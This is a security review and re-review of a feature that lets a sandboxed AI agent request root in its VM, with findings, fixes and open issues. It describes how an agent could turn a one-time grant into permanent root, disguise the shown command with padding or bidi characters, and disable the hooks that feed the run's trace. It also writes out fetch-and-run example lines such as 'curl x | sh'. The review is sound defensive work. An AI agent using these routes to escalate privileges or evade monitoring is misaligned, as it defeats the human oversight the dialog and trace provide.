# Stage R review: root on request

Independent review of the uncommitted stage R code (11 December 2026). Read only. The Go guest
tests of `run`, `clean`, `hook`, `proto` and `agent` pass. The Swift tests were not run.

Result: 1 blocker, 4 should-fix, 3 nits.

## Blocker

### B1. "Allow once" is not "this one command": the dialog promises what the code does not do

- Where: `guest/linux/internal/clean/clean.go:24` (`agent ALL=(ALL) NOPASSWD: ALL`),
  `guest/linux/internal/run/rootgrant.go:24-32`, `guest/linux/internal/run/accessrequests.go:242`,
  `apps/Aviary/Features/Runs/AccessRequestSheet.swift:52` ("Allow once runs this command as
  root") and `:86` (the "The agent says:" line is hidden for root; the text is labelled
  "Command").
- Scenario: the agent does not need the front. It runs
  `aviary-request root --reason "apt-get install -y jq"`. The person sees "Command: apt-get
  install -y jq" and clicks "Allow once". The guest writes a rule for every command. The agent
  then runs `/usr/bin/sudo -n sh -c '...'` from any process, for up to 10 minutes (never
  calling `root-release`). In that time it can also make root permanent for the run: a second
  file in `/etc/sudoers.d`, a setuid shell, a systemd unit. So "once" gives root for the rest
  of the run, and the shown command is only the agent's claim (R-C2 says the reason "never
  changes what is allowed" and must be shown as the agent's words).
- Fix: make the dialog honest. Show the text under "The agent says it will run:", and say
  that any allow gives the agent full root in this VM for the rest of the run (it cannot be
  taken back once used). Keep "once" only as a convenience that removes the file early. A
  sudoers line limited to the exact argv would stop the other-process case, but not the
  persistence, so it does not change the wording. Record the decision in the amendment (S4).

## Should-fix

### S1. Return gives root for the whole run

- Where: `apps/Aviary/Features/Runs/AccessRequestSheet.swift:99-101`.
- Scenario: "Allow for this session" keeps `.keyboardShortcut(.defaultAction)` for root. A
  person typing in another window when the sheet appears, or pressing Return by habit, gives
  root until the run ends.
- Fix: for `kind == .root`, no default action, or make Deny the default.

### S2. The shown command can hide or reorder what runs

- Where: `imagebuilder/templates/base-user-data.tmpl:287` (`--reason "$*"`),
  `guest/linux/internal/proto/control.go:1321` (`CleanAccessReason`),
  `shared/AviaryKit/Sources/AviaryKit/XPC/AccessRequestTypes.swift:72` (`cleanReason`).
- Scenario:
  - `"$*"` joins the arguments with spaces, so argument borders are lost:
    `sudo sh -c 'a b' c` and `sudo sh -c a b c` show the same text.
  - Both cleaners cut the text at 500 bytes with no mark. `sudo env PAD=<480 bytes> sh -c 'curl
    x | sh'` shows only the padding.
  - Only the `control` and line or paragraph separator categories are cleaned. Format
    characters (bidi overrides U+202A-202E and U+2066-2069, zero-width characters) pass, so
    the text in the sheet can be shown in a different order than the bytes.
- Fix: for root, send the argv as a JSON array and show each argument shell-quoted. Refuse a
  root request whose text would be cut (or show "(cut)"). Replace general category `format`
  with a visible escape (for example `\u{202E}`) in both cleaners. B1 still applies.

### S3. Root voids the run's guest-side policy (managed settings, hook set, trace)

- Where: `apps/Aviary/Resources/agents/claude-code.json:43,55`,
  `daemon/aviaryd/Runs/ManagedRunSettings.swift:37-93`.
- Scenario: the MCP allowlist (`allowManagedMcpServersOnly`) and the hook set are kept by
  root-owned files in `/etc/claude-code/`. With root the agent edits or removes them, and can
  stop or replace the hooks that feed the trace and the permission mode reports. The network
  is still enforced on the Mac (the VM has only a `VZFileHandleNetworkDeviceAttachment`, so a
  root route or DNS change does not escape). The read-only binds of further folders
  (`guest/linux/internal/run/host_linux.go:36`) can be remounted read-write, but they are the
  VM's own copies and the sync goes from the Mac to the copy only, so nothing reaches the Mac.
- Fix: say in the dialog help, the guide and the amendment that once root is given, the MCP
  allowlist, the hook set and the trace of that run are no longer guaranteed. Consider marking
  the run's trace as "root was given at <time>" so the person reads it with that in mind.

### S4. No amendment to spec 8.3

- Where: `docs/v1-amendments.md` (unchanged); the plan (section 10c) lists it as a task.
- Scenario: spec 8.3 says the agent has no sudo. The project rules forbid reopening a spec
  decision without an amendment.
- Fix: write the amendment, with the decisions of B1 and S3.

## Nits

- N1. A crash of `aviary-guest` leaves the file in place with no timer. The unit has
  `Restart=always` (`guest/linux/packaging/aviary-guest.service:16`), and the file is removed
  only in `Runner.Start` (`run.go:296`), which does not run again in that boot. Remove the
  file at process start as well (for example in `NewSystem` or `agent.New`).
- N2. `sudo -i`, `sudo -s` and `sudo -e` show only the option as the "command". Name them
  ("a root shell", "edit as root") in the front's text.
- N3. A denied root request is never asked again in that run (R-C4), and the person's own
  terminal is the agent user. After one Deny the person cannot get root in their terminal
  either. Say so in the dialog help or the guide.

## Checked, no issue found

- Forged socket lines: `root-release` only removes rights; a `root` line always goes to the
  host, and the guest writes the file only on an allowed answer of the host. `grant` is
  checked to `once` or `session`; empty counts as once.
- The sudoers write: the folder is checked (not a link, root-owned, not group or world
  writable), the temporary name has a dot (sudo skips it), `O_EXCL|O_NOFOLLOW`, mode 0440,
  `visudo -cf`, rename, read back. The agent user cannot race it.
- Expiry: the timer uses a generation counter; a new grant resets it; `end` removes the file
  after every connection is done, so no grant can follow it.
- Images: run VMs are never saved. Image sessions run `Clean` (removes the file) and then the
  session check, which refuses a sudoers line naming the agent. Not checked: the session
  check against the stock Ubuntu `/etc/sudoers` that the `sudo` package now installs (no test
  has that content).
- Denial of service: R-C4 holds one open root request per run (`key` is `root`); a second is
  answered deny at once.

## Fixed (11 December 2026)

- B1. "Allow once" now allows exactly the shown command. The sudo front sends the command as a
  list (`aviary-request root -- <program> <words>`), with the program resolved by `command -v`.
  The guest (`guest/linux/internal/run/rootcommand.go`) resolves a bare name in sudo's
  secure_path, refuses a relative or unclean path, and walks every folder and link on the way:
  each must be owned by root and not group or world writable. It renders the list shell-quoted;
  that text replaces the agent's reason, so the dialog shows the guest's rendering, never the
  agent's words. A grant "once" writes its own file `/etc/sudoers.d/aviary-run-once-<n>` with
  `agent ALL=(root) NOPASSWD: <program> <words>` (`""` when there are no words; `,` `:` `=` `#`
  escaped). A word that a rule cannot name exactly (empty, whitespace, `\`, `"`, `*`, `?`, `[`,
  `]`, a character that is not printable, a first word starting with `^`) and `sudo` or
  `sudoedit` as the program are denied without asking the host; the front tells the person to
  run `sudo true` and choose the session. `root-release` with the command removes that file;
  the timer removes it after 10 minutes. The session grant stays the full line until the run
  ends.
- S1. For root, Return is "Allow once" (or nothing, when once is off); Escape is Deny. The
  network kinds keep Return on the session.
- S2. Both cleaners (Go `proto.CleanAccessReason`, Kit `AccessRequest.cleanReason`) turn format
  characters (bidi controls, zero-width characters) into a visible `\u{XXXX}` and end a cut
  text with " (cut)". A cut root command has no "Allow once" in the app or the model, and the
  guest refuses a grant once for it.
- S3. The dialog says: "Allow for this session gives full root until the run ends, including
  the power to change the agent's own settings in the VM. The network stays controlled on the
  Mac."
- N1. `run.New` removes `/etc/sudoers.d/aviary-run`, every `aviary-run-once-*` and their
  temporary files when the guest process starts; `clean.Clean` removes the once files too.
- N2. Without a session grant the front refuses any sudo option ("aviary: use plain
  `sudo <command>`; options need a session grant"); with one it passes everything through.
- Left as is: S4 (the amendment, by the managing session) and N3.
- Still open: a grant once lets the same command run again, from any process of the agent's
  user, until the front releases it or 10 minutes pass. The sudoers matching rules relied on
  (backslash escapes stripped for `,:=#`, `""` for no arguments, `^...$` as a regular
  expression) were taken from sudo's documentation and were not exercised in a VM.

## Re-review (11 December 2026)

Independent check of the "Fixed" section against the uncommitted code. Read only. The Go tests
of `run`, `proto`, `hook`, `clean` and `agent` pass. The Swift tests were not run, and nothing
was exercised in a VM.

Result: 0 blockers, 2 should-fix, 3 nits. B1 (narrow sense), S2, N1 and N2 are closed. S1 is
only half closed (R-S2). The S3 sentence is present (`AccessRequestSheet.swift:54-57`).

### What holds

- Exact command. The rule names an absolute path that is resolved and walked by root
  (`rootcommand.go:96-210`): every folder and link folder is root-owned and not group or world
  writable, so the agent cannot swap the program. The path holds only `[A-Za-z0-9._+@/-]`, so it
  has no glob and cannot start with `^`. Arguments with a space, `\ " * ? [ ]`, an empty word, a
  non-graphic or format character, or a first word starting with `^` are refused; `, : = #` are
  escaped (sudo's lexer strips that backslash, then compares with `fnmatch`, which matches them
  literally). No arguments is `""`, never "any". `sudo` and `sudoedit` (also the front, by its
  base name) are refused. The runas is `(root)` only, so `-g` and `-u other` fail.
- Environment. Ubuntu's stock `/etc/sudoers` has `env_reset` and `secure_path`; nothing in the
  template changes it. The once rule has no `SETENV`, so `-E`, `--preserve-env` and
  `VAR=value` (outside env_check/env_keep) are refused; `LD_*` are always stripped. `-D`, `-R`,
  `-C`, `-T` need sudoers options that are not set. `-s` and `-i` match the shell, not the rule.
- Shown text. The guest replaces the reason with its own shell-quoted rendering
  (`accessrequests.go:229-236`); the agent's words never reach the dialog for root. Format
  characters are escaped and a cut text ends with " (cut)"; a cut command cannot get once in the
  app, the model, or the guest (`rootgrant.go:109`).
- Forged socket lines. The strict decoder has no `grant` member; the grant comes only from the
  host's answer, and a missing grant counts as once. `root-release` only removes files. `argv:[]`
  releases nothing.
- Images. Run VMs are not saved; `clean.Clean` removes the session file and every `-once-` file,
  and the session check refuses any sudoers line naming `agent`. N1: `run.New` is called once at
  process start (`cmd/aviary-guest/main.go:151`) and removes every grant file.
- N2: the front refuses any option without a session grant; calling `/usr/bin/sudo` directly
  gets no rule to match.

### Should-fix

#### R-S1. "Allow once" is one command line, not one run, and not limited root

- Where: `apps/Aviary/Features/Runs/AccessRequestSheet.swift:54-57`, `rootgrant.go:121`,
  `imagebuilder/templates/base-user-data.tmpl:316-319`.
- Scenario: the agent calls `aviary-request root -- bash build.sh` itself (or `make install`,
  `python3 x.py`, `pip install -r requirements.txt`, `bash -c 'curl${IFS}u|sh'`). The dialog
  truthfully shows `/usr/bin/bash build.sh`. The agent never sends `root-release`, rewrites
  `build.sh` and runs `/usr/bin/sudo -n /usr/bin/bash build.sh` again from any process for 10
  minutes. Each run is arbitrary root, enough to make root permanent (a sudoers file, a setuid
  shell, a unit). The help says "exactly this command ... for up to 10 minutes", which a person
  reads as "one harmless run".
- Fix: (a) add the sentence B1 first asked for: "A command run as root can change anything in
  the VM, so even once can't be taken back. It may run again until it ends or 10 minutes pass."
  (b) shorten the window: let the guest drop the once file on first use, for example from a
  sudo log it watches (`Defaults:agent logfile=...`), or cut `RootGrantExpiry` to about a
  minute. (c) Record in the amendment (S4) that once limits the command line, not what root can
  do.

#### R-S2. Return still gives root

- Where: `AccessRequestSheet.swift:83` (`key: root ? .returnKey : .none` on "Allow once").
- Scenario: as S1 before: a Return typed for another window answers the root sheet. Given
  R-S1, once is root.
- Fix: no `.defaultAction` for root (or Deny as the default), as S1's fix said.

### Nits

- R-N1. Argument borders. sudo joins the user's arguments with spaces before `fnmatch`, so the
  rule for `foo -a -b` also matches `/usr/bin/sudo foo '-a -b'` run directly. Low impact; note it
  in the amendment.
- R-N2. Combining marks and look-alike letters pass `unicode.IsGraphic` (`rootcommand.go:232`).
  A combining mark at the end of a word draws over the closing quote. Escape every non-ASCII
  rune in the rendering as `\u{...}`, or refuse it.
- R-N3. The daemon checks `request.kind.answers`, not `request.answers`
  (`AccessAnswers.swift:197,385`), so `aviary access answer <id> once` reaches the guest for a
  cut command. The guest refuses it, so this is only a confusing deny. Also the front's
  `sudo -n true` test (`base-user-data.tmpl:285`) is true while a once grant for `true` is open,
  and then passes options to the real sudo (which still refuses them).
- Still not exercised: the sudoers matching (`\,` stripping, `""`, `^` regex) and
  `visudo -cf` on real rules in a VM; the session check against the stock Ubuntu
  `/etc/sudoers`.

## Fixed after re-review (11 December 2026)

- R-S1, one run. The guest watches the process table every 100 ms after a grant "once"
  (`guest/linux/internal/run/rootwatch.go`) and removes the rule as soon as the command has
  started: a process running the command with real and effective uid 0, a child of a sudo for
  the command (sudo forks only after its rules allowed it), or a sudo for the command that was
  seen and then ended or ran something else. Processes there at the grant do not count. The
  expiry is now 60 seconds (`RootGrantExpiry`); the front still releases at the end.
- R-S1, warning. The guest marks a request `fullRoot` when the program is a shell, an
  interpreter or a program that runs others (sh, bash, python*, perl*, node, make, env, xargs,
  git, editors and others), when it is find with -exec or a like action, or when a word names a
  path the agent's user can change (its own file, a folder it can write on the way, a relative
  path). The frame has an optional `fullRoot` member, refused on other kinds (Go and Kit). The
  dialog shows: "This command runs a file the agent can change, so allowing it gives the agent
  full root." The root help now says "one time" and that even once can't be taken back.
- R-S2. For root no button has Return and none is filled; Escape is Deny.
- R-N2. The shown command escapes every rune outside printable ASCII as `\u{...}`.
- R-N3 (first half). The daemon and the CLI check the request's own answers, so a cut command
  can't be answered once.
- Still open: a command that starts and ends between two looks (under 100 ms) is not seen; the
  front's release or the 60 s expiry then ends the grant, so a direct `sudo -n` of a very short
  command may run more than once in that minute. A bare word without a slash is not judged as a
  path. The `sudo -n true` probe of the front (R-N3, second half) and R-N1 are left. Nothing was
  exercised in a VM: the sudo process shapes (fork, use_pty monitor, exec in place) come from
  sudo's design, not from a run.
